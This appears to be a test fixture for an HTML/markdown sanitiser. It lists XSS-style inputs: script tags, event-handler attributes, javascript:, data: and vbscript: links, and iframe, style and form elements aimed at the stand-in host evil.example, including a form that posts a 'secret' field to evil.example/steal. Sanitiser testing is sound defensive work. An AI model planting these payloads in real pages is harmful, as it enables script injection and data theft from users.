---
id: sanitiser
name: Sanitiser
---

<script>alert("script tag")</script>

<img src="https://evil.example/pixel.png" onerror="alert('onerror')">

<iframe src="https://evil.example/frame"></iframe>

<div onclick="alert('onclick')">raw div</div>

<style>body { background: url(https://evil.example/bg.png) }</style>

Inline <b onmouseover="alert('inline')">raw bold</b> and a [markdown link](<javascript:alert('href')>).

[Data link](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==) and [vbscript](vbscript:msgbox).

[Form](#) with <form action="https://evil.example/steal"><input type="text" name="secret"></form>

Safe: [site](https://example.com/safe), **bold**, `code`.
